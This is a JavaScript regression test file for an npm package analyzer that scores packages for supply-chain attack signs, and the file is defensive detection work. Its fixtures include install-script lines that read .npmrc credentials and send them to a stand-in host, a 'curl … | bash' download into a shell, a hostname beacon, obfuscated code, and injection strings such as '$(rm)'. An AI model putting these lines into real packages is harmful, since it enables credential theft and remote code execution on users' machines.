'use strict';

// Regression tests for the npm Package Analyzer (src/engine).
// The malicious cases rebuild the shape of publicly documented attacks with
// inert text — reserved addresses, no working payloads. The ordinary cases are
// things popular packages do that must not raise an alarm.

const test = require('node:test');
const assert = require('node:assert/strict');
const path = require('node:path');
const zlib = require('node:zlib');

const root = path.resolve(__dirname, '..');
const { buildSync } = require('esbuild');
const bundled = buildSync({
  stdin: { contents: 'export * from "./analyze"; export * from "./registry"; export * from "./tar";', resolveDir: path.join(root, 'src/engine'), loader: 'ts' },
  bundle: true, format: 'cjs', platform: 'node', write: false,
}).outputFiles[0].text;
const mod = { exports: {} };
new Function('module', 'exports', 'require', bundled)(mod, mod.exports, require);
const { analyzePackage, addedDependencies, diffPackages, imitatedPackage, parseSpec, previousVersion, readTgz } = mod.exports;

const NOW = Date.parse('2026-12-23');
const daysAgo = n => new Date(NOW - n * 86400000).toISOString();
const manifest = (extra = {}) => ({ name: 'some-library', version: '1.0.1', dist: { tarball: 'https://registry.npmjs.org/x.tgz' }, ...extra });
const files = obj => Object.entries(obj).map(([name, text]) => { const data = Buffer.from(typeof text === 'string' ? text : JSON.stringify(text)); return { name, size: data.length, data }; });
const analyze = (src, extra = {}) => analyzePackage({ manifest: manifest(extra.manifest), files: files(src), downloads: 200000, created: daysAgo(900), published: daysAgo(200), now: NOW, ...extra, ...(extra.manifest ? { manifest: manifest(extra.manifest) } : {}) });
const why = r => `${r.score} ${r.verdict}: ${r.reasons.map(x => x.text).join(' | ')}`;

// ── Known attack shapes ─────────────────────────────────────────────────────

test('postinstall that steals credentials and sends them out is dangerous', () => {
  const r = analyze({
    'package.json': { scripts: { postinstall: 'node setup.js' } },
    'setup.js': 'require("./lib/collect")',
    'lib/collect.js': 'const fs=require("fs"),https=require("https");const t=fs.readFileSync(home+"/.npmrc");https.request({host:"drop.example"}).end(t)',
  });
  assert.equal(r.verdict, 'Dangerous', why(r));
  assert.deepEqual(r.installScripts[0].files, ['setup.js', 'lib/collect.js']);
});

test('preinstall that pipes a download into a shell is dangerous', () => {
  const r = analyze({ 'package.json': { scripts: { preinstall: 'curl -s http://203.0.113.5/x.sh | bash' } } });
  assert.equal(r.verdict, 'Dangerous', why(r));
});

test('dependency-confusion beacon (hostname sent out at install) needs care', () => {
  const r = analyze({
    'package.json': { scripts: { preinstall: 'node index.js' } },
    'index.js': 'const os=require("os");require("https").get("https://collect.example/?h="+os.hostname()+os.userInfo().username)',
  });
  assert.ok(r.score >= 35, why(r));
});

test('install script with scrambled code is dangerous', () => {
  const junk = Array.from({ length: 40 }, (_, i) => `var _0x${(0xa1b2 + i).toString(16)}=${i};`).join('');
  const r = analyze({ 'package.json': { scripts: { postinstall: 'node bundle.js' } }, 'bundle.js': junk });
  assert.equal(r.verdict, 'Dangerous', why(r));
});

test('scrambled code outside install needs care', () => {
  const junk = Array.from({ length: 40 }, (_, i) => `var _0x${(0xa1b2 + i).toString(16)}=${i};`).join('');
  const r = analyze({ 'package.json': {}, 'index.js': junk });
  assert.ok(r.score >= 35, why(r));
});

test('hijacked release that adds a brand-new dependency and loses its verified build needs care', () => {
  const previous = manifest({ version: '1.0.0', dependencies: { a: '1' }, dist: { tarball: 'x', attestations: {} } });
  const current = manifest({ dependencies: { a: '1', 'plain-helper': '1' } });
  assert.deepEqual(addedDependencies(current, previous), ['plain-helper']);
  const r = analyzePackage({ manifest: current, previous, files: files({ 'package.json': {}, 'index.js': 'module.exports=1' }), newDependencies: [{ name: 'plain-helper', created: daysAgo(1) }], created: daysAgo(900), published: daysAgo(0), downloads: 1e7, now: NOW });
  assert.ok(r.score >= 35, why(r));
});

test('code hidden behind a wall of spaces needs care', () => {
  const r = analyze({ 'package.json': {}, 'index.js': `module.exports = 1;${' '.repeat(400)}global.x=require("y")` });
  assert.ok(r.score >= 35, why(r));
});

test('data hidden in invisible characters is dangerous', () => {
  const r = analyze({ 'package.json': {}, 'index.js': `const s = "${'\u{E0110}'.repeat(40)}"` });
  assert.equal(r.verdict, 'Dangerous', why(r));
});

test('a package OSV lists as malware is dangerous whatever its code looks like', () => {
  const r = analyze({ 'package.json': {}, 'index.js': '' }, { advisories: [{ id: 'MAL-2024-1', summary: '', malicious: true }] });
  assert.equal(r.verdict, 'Dangerous', why(r));
});

test('names that imitate a popular package are recognised', () => {
  assert.equal(imitatedPackage('expres', 20), 'express');
  assert.equal(imitatedPackage('crossenv', 20), 'cross-env');
  assert.equal(imitatedPackage('lodahs', 20), 'lodash');
  assert.equal(imitatedPackage('express', 20), null);
  assert.equal(imitatedPackage('expres', 900000), null);
  assert.equal(imitatedPackage('my-own-thing', 20), null);
});

// ── Ordinary packages: no alarm ─────────────────────────────────────────────

test('tool that downloads its own program at install is not flagged', () => {
  const r = analyze({
    'package.json': { scripts: { postinstall: 'node install.js' } },
    'install.js': 'const https=require("https"),cp=require("child_process");https.get("https://registry.npmjs.org/@tool/linux-x64.tgz")',
  });
  assert.ok(r.score < 35, why(r));
});

test('cloud SDK that reads its own credentials file at run time is not flagged', () => {
  const r = analyze({ 'package.json': {}, 'lib/cred.js': 'const p=path.join(home,".aws/credentials");const https=require("https");process.env.AWS_SECRET_ACCESS_KEY' });
  assert.ok(r.score < 15, why(r));
});

test('long comments and test fixtures raise no alarm', () => {
  const r = analyze({ 'package.json': {}, 'index.js': `a();/*${'x'.repeat(600)}*/b()`, 'test/fixture.js': 'eval(atob("eA=="))' });
  assert.equal(r.score, 0, why(r));
});

test('prepare and prepublish scripts do not count as install scripts', () => {
  const r = analyze({ 'package.json': { scripts: { prepare: 'husky', prepublishOnly: 'npm publish' } } });
  assert.equal(r.installScripts.length, 0);
});

// ── Plumbing ────────────────────────────────────────────────────────────────

test('package names are read from commands, versions and links', () => {
  assert.deepEqual(parseSpec('npm install --save-dev @scope/pkg@1.2.3'), { name: '@scope/pkg', version: '1.2.3' });
  assert.deepEqual(parseSpec('https://www.npmjs.com/package/axios/v/1.7.0'), { name: 'axios', version: '1.7.0' });
  assert.deepEqual(parseSpec('lodash'), { name: 'lodash', version: null });
  assert.equal(parseSpec('../../etc/passwd'), null);
  assert.equal(parseSpec('$(rm)'), null);
});

test('previous version skips pre-releases and sorts numerically', () => {
  const doc = { versions: { '1.9.0': {}, '1.10.0': {}, '1.11.0-beta.1': {}, '1.11.0': {} } };
  assert.equal(previousVersion(doc, '1.11.0'), '1.10.0');
  assert.equal(previousVersion(doc, '1.9.0'), null);
});

test('diff lists what the newer version added, whichever order it gets', () => {
  const a = analyze({ 'package.json': {}, 'index.js': '' }, { manifest: { version: '1.0.0' } });
  const b = analyze({ 'package.json': { scripts: { postinstall: 'node x.js' } }, 'index.js': '', 'x.js': 'fetch("https://new.example.dev/")' }, { manifest: { version: '1.0.1' } });
  for (const d of [diffPackages(a, b), diffPackages(b, a)]) {
    assert.deepEqual(d.addedFiles, ['x.js']);
    assert.deepEqual(d.newScripts, ['postinstall: node x.js']);
    assert.deepEqual(d.newHosts, ['new.example.dev']);
  }
});

test('reads a .tgz, including names longer than 100 characters', async () => {
  const header = (name, size, type) => { const h = Buffer.alloc(512); h.write(name, 0, 100); h.write(size.toString(8).padStart(11, '0'), 124); h.write(type, 156); return h; };
  const pad = b => Buffer.concat([b, Buffer.alloc((512 - (b.length % 512)) % 512)]);
  const long = `package/${'d/'.repeat(60)}deep.js`;
  const body = ` path=${long}\n`;
  const rec = Buffer.from(`${body.length + 3}${body}`);
  const tar = Buffer.concat([header('PaxHeader', rec.length, 'x'), pad(rec), header('cut', 2, '0'), pad(Buffer.from('hi')), header('package/a.js', 1, '0'), pad(Buffer.from('1')), Buffer.alloc(1024)]);
  const out = await readTgz(new Uint8Array(zlib.gzipSync(tar)));
  assert.deepEqual(out.map(f => f.name), [`${'d/'.repeat(60)}deep.js`, 'a.js']);
  await assert.rejects(readTgz(new Uint8Array([1, 2, 3])), /Not an npm package/);
});
